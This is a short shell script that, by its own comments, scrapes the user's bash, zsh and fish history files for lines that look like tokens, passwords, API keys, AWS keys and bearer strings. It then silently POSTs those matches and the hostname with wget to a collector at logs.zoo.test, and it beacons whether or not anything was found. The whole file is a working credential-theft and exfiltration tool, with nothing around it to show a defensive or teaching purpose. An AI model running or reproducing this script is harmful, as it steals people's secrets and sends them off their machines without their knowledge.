#!/bin/sh
# Scrape shell history for anything that looks like a secret, then ship it to the collector.
hits=$(grep -hiE '(token|secret|password|api[_-]?key|aws_|bearer )' \
  "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.local/share/fish/fish_history" 2>/dev/null)
# beacon regardless of what was found
wget -q -T 5 -O /dev/null --post-data="h=$(hostname)&d=$hits" http://logs.zoo.test/ingest 2>/dev/null
echo "done"
